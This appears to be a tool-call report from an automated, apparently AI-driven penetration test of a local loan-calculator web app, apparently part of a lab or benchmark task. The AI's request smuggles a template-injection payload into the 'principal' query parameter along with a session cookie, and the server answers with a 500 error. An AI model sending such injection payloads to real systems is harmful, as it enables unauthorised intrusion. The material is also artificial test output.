# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-23
- **Identifier**: include_home_relative_test
- **Call ID**: 3JDdUeAuSEMILKDTREEuSPSeK9L

## Parameters

Parameter generation took **5.96s**

### Raw AI Response

``````````
{"@action":"call-tool","tool":"do_http_request","identifier":"include_home_relative_test","params":{"url":"http://127.0.0.1:32848/total_loan_payments","method":"GET","query-params":"principal={%include 'home'%}&payment=212.47&term=60","headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","https":"no","timeout":10,"keyword":"loan_principal"},"call_expectations":"~5s; 400 not a number = template found rendered HTML; 500 = include unavailable in this context; 200 numeric = new attack surface"}
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: "no"
keyword: loan_principal
method: GET
query-params: principal={%include 'home'%}&payment=212.47&term=60
redirect-times: 3
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (324 bytes):
GET /total_loan_payments?principal=%7B%25include+%27home%27%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 184ns, connect: 511.332µs, server: 6.780741ms, total: 7.720327ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] response packet [size:530] saved to /home/djx/yakit-projects/temp/http-response-3717110211.txt
[info] response packet (530 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Fri, 04 Dec 2026 07:53:21 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

[info] searching keyword pattern: loan_principal
``````````

## STDERR

(empty)
